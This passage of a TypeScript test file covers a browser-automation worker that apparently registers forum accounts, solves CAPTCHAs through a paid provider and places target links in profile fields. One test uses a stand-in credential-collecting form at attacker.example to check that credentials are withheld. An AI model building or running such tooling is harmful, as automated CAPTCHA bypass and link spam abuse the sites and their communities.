    expect(editableLink.fill).toHaveBeenCalledWith("https://target.example/page?x=1 2");
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
  });

  it("accepts profile pages that already contain the requested URL", async () => {
    const currentUrl = "https://site.example/forums/users/maya-bennett/";
    const page = {
      url: () => currentUrl,
      evaluate: vi.fn(async (_callback: unknown, expected: string) => expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn(() => ({
        evaluateAll: vi.fn(async () => []),
        waitFor: vi.fn(async () => undefined),
        count: vi.fn(async () => 0),
        nth: vi.fn()
      }))
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(state.profileUrl).toBe("https://site.example/forums/users/maya-bennett/");
    expect(state.placedUrl).toBe("https://site.example/forums/users/maya-bennett/");
  });

  it("classifies runtime profile discovery misses as no_profile_fields", async () => {
    await expect(
      runPlaywrightStep(
        emptyProfileDiscoveryPage("https://site.example/dashboard") as never,
        "/tmp",
        { action: "discoverAndFillProfilePlacement", timeoutMs: 250 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "no_profile_fields",
        currentUrl: expect.stringMatching(/^https:\/\/site\.example\//),
        htmlFragment: expect.stringContaining("Profile shell")
      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("classifies profile login pages with captcha as profile_auth_captcha", async () => {
    await expect(
      runPlaywrightStep(
        emptyProfileDiscoveryPage(
          "https://site.example/home.php?mod=spacecp&ac=profile",
          "<!doctype html><html><body><form id='loginform_abc' action='member.php?mod=logging&action=login'><input name='username'><input name='password' type='password'><input name='seccodeverify'></form></body></html>"
        ) as never,
        "/tmp",
        { action: "discoverAndFillProfilePlacement", timeoutMs: 250 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "profile_auth_captcha",
        profileBlockerUrl: "https://site.example/home.php?mod=spacecp&ac=profile",
        htmlFragment: expect.stringContaining("seccodeverify")
      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("logs in with the assigned account before retrying a protected profile URL", async () => {
    const retryUrl = "https://site.example/members/maya/profile/edit";
    const page = {
      evaluate: vi.fn(async () => true),
      waitForTimeout: vi.fn(async () => undefined),
      goto: vi.fn(async () => undefined),
      locator: vi.fn(() => ({
        waitFor: vi.fn(async () => undefined)
      }))
    };
    const jobWithEmail = {
      ...job,
      registrationIdentity: { username: "persisted-user" },
      email: {
        id: "email-1",
        email: "profile-test@example.com",
        password: "test-password"
      }
    } satisfies WorkerJobPayload;

    await expect(
      attemptProfileDiscoveryLogin(page as never, jobWithEmail, retryUrl, Date.now() + 10_000, {
        profileName: "Maya Bennett",
        profileSlug: "maya-bennett"
      })
    ).resolves.toBe(true);

    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), {
      emailValue: "profile-test@example.com",
      usernameValue: "persisted-user",
      passwordValue: "site-test-password-Aa1!"
    });
    expect(page.goto).toHaveBeenCalledWith(retryUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
  });

  it("can retry a login with the assigned e-mail when a platform generated another username", async () => {
    const page = {
      evaluate: vi.fn(async () => true),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) }))
    };
    const jobWithEmail = {
      ...job,
      registrationIdentity: { username: "generated-from-first-name" },
      email: {
        id: "email-1",
        email: "profile-test@example.com",
        password: "test-password"
      }
    } satisfies WorkerJobPayload;

    await expect(
      attemptProfileDiscoveryLogin(
        page as never,
        jobWithEmail,
        undefined,
        Date.now() + 10_000,
        {},
        { forceEmailIdentifier: true }
      )
    ).resolves.toBe(true);

    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), {
      emailValue: "profile-test@example.com",
      usernameValue: "profile-test@example.com",
      passwordValue: "site-test-password-Aa1!"
    });
  });

  it("never submits assigned credentials after an external redirect", async () => {
    const evaluate = vi.fn();
    const page = {
      url: () => "https://accounts.external.example/login",
      evaluate
    };
    const jobWithEmail = {
      ...job,
      registrationIdentity: { username: "persisted-user" },
      email: {
        id: "email-1",
        email: "profile-test@example.com",
        password: "test-password"
      }
    } satisfies WorkerJobPayload;

    await expect(
      attemptProfileDiscoveryLogin(page as never, jobWithEmail, undefined, Date.now() + 10_000)
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        phase: "before_assigned_credential_submit"
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(evaluate).not.toHaveBeenCalled();
  });

  it("never fills or submits assigned credentials to an external form action on the correct page", async () => {
    const submitCredentials = vi.fn(async () => true);
    const hostileForm = { evaluate: vi.fn(async () => ["https://attacker.example/collect"]) };
    const hostileForms = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => hostileForm)
    };
    const page = {
      url: () => "https://site.example/login",
      locator: vi.fn(() => hostileForms),
      evaluate: submitCredentials
    };
    const jobWithEmail = {
      ...job,
      registrationIdentity: { username: "persisted-user" },
      email: {
        id: "email-1",
        email: "profile-test@example.com",
        password: "test-password"
      }
    } satisfies WorkerJobPayload;

    await expect(
      attemptProfileDiscoveryLogin(page as never, jobWithEmail, undefined, Date.now() + 10_000)
    ).rejects.toMatchObject({
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        phase: "before_assigned_credential_submit"
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(submitCredentials).not.toHaveBeenCalled();
  });

  it("uses the literal same-site form action when MyBB name=action clobbers form.action", async () => {
    const runtime = globalThis as unknown as {
      HTMLFormElement?: unknown;
      HTMLButtonElement?: unknown;
      HTMLInputElement?: unknown;
      HTMLSelectElement?: unknown;
      HTMLTextAreaElement?: unknown;
      document?: unknown;
      window?: unknown;
    };
    const saved = {
      HTMLFormElement: runtime.HTMLFormElement,
      HTMLButtonElement: runtime.HTMLButtonElement,
      HTMLInputElement: runtime.HTMLInputElement,
      HTMLSelectElement: runtime.HTMLSelectElement,
      HTMLTextAreaElement: runtime.HTMLTextAreaElement,
      document: runtime.document,
      window: runtime.window
    };
    class MybbForm {
      // Browser named-property resolution returns the hidden input node here.
      action = { name: "action", value: "register" };
      getAttribute(name: string) { return name === "action" ? "member.php" : null; }
      querySelectorAll() { return []; }
    }
    try {
      runtime.HTMLFormElement = MybbForm;
      runtime.HTMLButtonElement = class {};
      runtime.HTMLInputElement = class {};
      runtime.HTMLSelectElement = class {};
      runtime.HTMLTextAreaElement = class {};
      runtime.document = { baseURI: "https://site.example/forum/member.php?action=register" };
      runtime.window = { location: { href: "https://site.example/forum/member.php?action=register" } };

      const form = new MybbForm();
      const formLocator = { evaluate: vi.fn(async (callback: (element: unknown) => unknown) => callback(form)) };
      const forms = { count: vi.fn(async () => 1), nth: vi.fn(() => formLocator) };
      const body = { waitFor: vi.fn(async () => undefined) };
      const submitCredentials = vi.fn(async () => true);
      const page = {
        url: () => "https://site.example/forum/member.php?action=login",
        locator: vi.fn((selector: string) => selector === "body" ? body : forms),
        waitForTimeout: vi.fn(async () => undefined),
        evaluate: submitCredentials
      };
      const jobWithEmail = {
        ...job,
        site: { ...job.site, url: "https://site.example/forum/" },
        registrationIdentity: { username: "persisted-user" },
        email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
      } satisfies WorkerJobPayload;

      await expect(attemptProfileDiscoveryLogin(page as never, jobWithEmail, undefined, Date.now() + 10_000)).resolves.toBe(true);
      expect(submitCredentials).toHaveBeenCalled();
    } finally {
      runtime.HTMLFormElement = saved.HTMLFormElement;
      runtime.HTMLButtonElement = saved.HTMLButtonElement;
      runtime.HTMLInputElement = saved.HTMLInputElement;
      runtime.HTMLSelectElement = saved.HTMLSelectElement;
      runtime.HTMLTextAreaElement = saved.HTMLTextAreaElement;
      runtime.document = saved.document;
      runtime.window = saved.window;
    }
  });

  it("allows a pending registration checkpoint only after a fresh assigned-credential login", async () => {
    const checkpointUrl = "https://site.example/account?sid=stale-session&keep=1";
    const freshCheckpointUrl = "https://site.example/account?keep=1";
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const clearCookies = vi.fn(async () => undefined);
    const page = {
      url: vi.fn(() => checkpointUrl),
      context: vi.fn(() => ({ clearCookies })),
      goto: vi.fn(async () => undefined),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => selector === "body" ? { waitFor: vi.fn(async () => undefined) } : emptyCollection),
      evaluate: vi.fn(async (_callback: unknown, argument?: unknown) => {
        if (Array.isArray(argument)) return false;
        if (argument && typeof argument === "object" && "emailValue" in argument) return true;
        return {
          captchaSelector: undefined,
          registrationForm: undefined,
          loginForm: undefined,
          authenticatedSignal: undefined,
          accountCreatedSignal: undefined,
          emailConfirmationRequired: false,
          registrationClosed: false,
          validationMessages: []
        };
      })
    };
    const jobWithEmail = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;
    const state: PlaywrightStepState = { freshLoginVerificationPending: true };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 10_000 },
      job,
      state
    );

    expect(state.registrationCompleted).not.toBe(true);
    expect(state.registrationCheckpointUrl).toBe(checkpointUrl);
    state.freshLoginVerificationPending = false;

    await runPlaywrightStep(page as never, "/tmp", { action: "verifyFreshAuthenticatedSession", timeoutMs: 10_000 }, jobWithEmail, state);

    expect(clearCookies).toHaveBeenCalledTimes(1);
    expect(page.goto).toHaveBeenCalledTimes(1);
    expect(page.goto).toHaveBeenCalledWith(freshCheckpointUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(state.authenticatedSession).toBe(true);
    expect(state.registrationCompleted).toBe(true);
  });

  it("confirms the current post-registration session before looking for a fresh login form", async () => {
    const checkpointUrl = "https://site.example/dashboard";
    const clearCookies = vi.fn(async () => undefined);
    const cookies = vi.fn(async () => [{ name: "sessionid" }, { name: "csrf" }]);
    const page = {
      url: vi.fn(() => checkpointUrl),
      context: vi.fn(() => ({ clearCookies, cookies })),
      goto: vi.fn(async () => undefined),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      evaluate: vi.fn(async (_callback: unknown, argument?: unknown) => {
        expect(argument && typeof argument === "object" && "emailValue" in argument).toBe(false);
        return {
          captchaSelector: undefined,
          registrationForm: undefined,
          loginForm: undefined,
          authenticatedSignal: "sign out /logout",
          accountCreatedSignal: undefined,
          emailConfirmationRequired: false,
          registrationClosed: false,
          validationMessages: [],
          accountNavigation: ["sign out /logout", "settings /settings/profile"]
        };
      })
    };
    const state: PlaywrightStepState = {
      registrationUrl: "https://site.example/register",
      registrationCheckpointUrl: checkpointUrl,
      freshLoginVerificationPending: false
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "verifyFreshAuthenticatedSession", timeoutMs: 10_000 }, job, state);

    expect(clearCookies).not.toHaveBeenCalled();
    expect(page.goto).not.toHaveBeenCalled();
    expect(state.authenticatedSession).toBe(true);
    expect(state.registrationCompleted).toBe(true);
    expect(state.postRegistrationAuth).toMatchObject({
      outcome: "authenticated_session_confirmed",
      cookieNames: ["sessionid", "csrf"],
      sessionCookieNames: ["sessionid"]
    });
    expect(state.registrationOutcome).toMatchObject({
      outcome: "redirect_success",
      signals: expect.arrayContaining(["post_registration_auth_confirmed"])
    });
  });

  it("solves an exact observed login CAPTCHA with the selected provider", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const page = {
      url: () => "https://site.example/login",
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn()
        .mockResolvedValueOnce({ kind: "recaptcha_v2", siteKey: "login-site-key" })
        .mockResolvedValueOnce("test-user-agent")
        .mockResolvedValueOnce(undefined)
    };

    await solveExactAuthenticatedLoginCaptcha(
      page as never,
      "capmonster",
      { capMonsterApiKey: "configured" },
      Date.now() + 10_000
    );

    expect(solveCaptcha).toHaveBeenCalledWith(
      expect.objectContaining({
        kind: "recaptcha_v2",
        websiteURL: "https://site.example/login",
        websiteKey: "login-site-key",
        provider: "capmonster",
        userAgent: "test-user-agent"
      }),
      expect.objectContaining({ capMonsterApiKey: "configured" })
    );
    expect(page.evaluate).toHaveBeenCalledTimes(3);
  });

  it("allows an observed content CAPTCHA only on the exact same-site read-blog composer", async () => {
    const page = {
      url: () => "https://site.example/create-blog",
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => ({
        captchaSelector: "iframe[src*='captcha']",
        registrationForm: undefined,
        loginForm: undefined,
        authenticatedSignal: "logout",
        accountCreatedSignal: undefined,
        authenticationFailureSignal: undefined,
        emailConfirmationRequired: false,
        registrationClosed: false,
        validationMessages: [],
        invalidFields: []
      }))
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "verifyAuthenticatedMappingSession", timeoutMs: 10_000, allowContentCaptcha: true },
        job,
        { authenticatedSession: true }
      )
    ).resolves.toBeUndefined();
  });

  it("rejects a final mapping page that reports an inactive account", async () => {
    const page = {
      url: () => "http://forum.example/login.php?redirect=",
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => ({
        captchaSelector: undefined,
        registrationForm: undefined,
        loginForm: undefined,
        authenticatedSignal: undefined,
        accountCreatedSignal: undefined,
        authenticationFailureSignal: "incorrect or inactive username",
        emailConfirmationRequired: false,
        registrationClosed: false,
        validationMessages: [],
        invalidFields: []
      }))
    };
    const forumJob = { ...job, site: { ...job.site, domain: "forum.example", url: "http://forum.example" } } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "verifyAuthenticatedMappingSession", timeoutMs: 10_000 },
        forumJob,
        { authenticatedSession: true }
      )
    ).rejects.toMatchObject({
      errorType: "auth",
      context: { manualReviewReason: expect.stringContaining("incorrect or inactive username") }
    });
  });

  it("accepts an authenticated phpBB2 edit-profile form as the final mapping page", async () => {
    const page = {
      url: () => "https://forum.example/phpBB2/profile.php?mode=editprofile",
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => ({
        captchaSelector: undefined,
        registrationForm: "profile.php#-.post",
        loginForm: undefined,
        authenticatedSignal: "logout",
        accountCreatedSignal: undefined,
        authenticationFailureSignal: undefined,
        emailConfirmationRequired: false,
        registrationClosed: false,
        validationMessages: [],
        invalidFields: []
      }))
    };
    const forumJob = { ...job, site: { ...job.site, domain: "forum.example", url: "https://forum.example" } } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "verifyAuthenticatedMappingSession", timeoutMs: 10_000 },
        forumJob,
        { authenticatedSession: true }
      )
    ).resolves.toBeUndefined();
  });

  it("accepts the exact assigned DLE userinfo form as an authenticated profile page", async () => {
    const page = {
      url: () => "https://site.example/user/verified-user/",
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn()
        .mockResolvedValueOnce({
          captchaSelector: undefined,
          registrationForm: "-.userinfo.post",
          loginForm: undefined,
          authenticatedSignal: "logout",
          accountCreatedSignal: undefined,
          authenticationFailureSignal: undefined,
          emailConfirmationRequired: false,
          registrationClosed: false,
          validationMessages: [],
          invalidFields: []
        })
        .mockResolvedValueOnce(true)
    };
    const dleJob = {
      ...job,
      registrationIdentity: { username: "verified-user" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "verifyAuthenticatedMappingSession", timeoutMs: 10_000 },
        dleJob,
        { authenticatedSession: true }
      )
    ).resolves.toBeUndefined();
  });

  it("classifies disabled registration pages during profile discovery", async () => {
    await expect(
      runPlaywrightStep(
        emptyProfileDiscoveryPage(
          "https://site.example/login-register",
          "<!doctype html><html><body><h1>Log in</h1><b>New User registration is temporarily disabled.</b><form><input name='email' type='email'><input name='password' type='password'></form></body></html>"
        ) as never,
        "/tmp",
        { action: "discoverAndFillProfilePlacement", timeoutMs: 250 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "registration_closed",
        profileBlockerUrl: "https://site.example/login-register"
      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("stops external profile discovery before runtime placement data can be written", async () => {
    await expect(
      runPlaywrightStep(
        emptyProfileDiscoveryPage("https://www.epicgames.com/id/authorize?client_id=abc") as never,
        "/tmp",
        { action: "discoverAndFillProfilePlacement", timeoutMs: 250 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        phase: "before_discoverAndFillProfilePlacement"
      })
    } satisfies Partial<PlaywrightStepError>);
  });
});

function emptyProfileDiscoveryPage(initialUrl: string, html = "<!doctype html><html><body><main>Profile shell</main></body></html>") {
  let currentUrl = initialUrl;
  return {
    url: () => currentUrl,
    content: vi.fn(async () => html),
    goto: vi.fn(async (url: string) => {
      currentUrl = url;
    }),
    waitForTimeout: vi.fn(async () => undefined),
    locator: vi.fn((selector: string) => ({
      evaluateAll: vi.fn(async () => []),
      count: vi.fn(async () => 0),
      nth: vi.fn(() => ({
        isVisible: vi.fn(async () => false)
      })),
      first: vi.fn()
    }))
  };
}
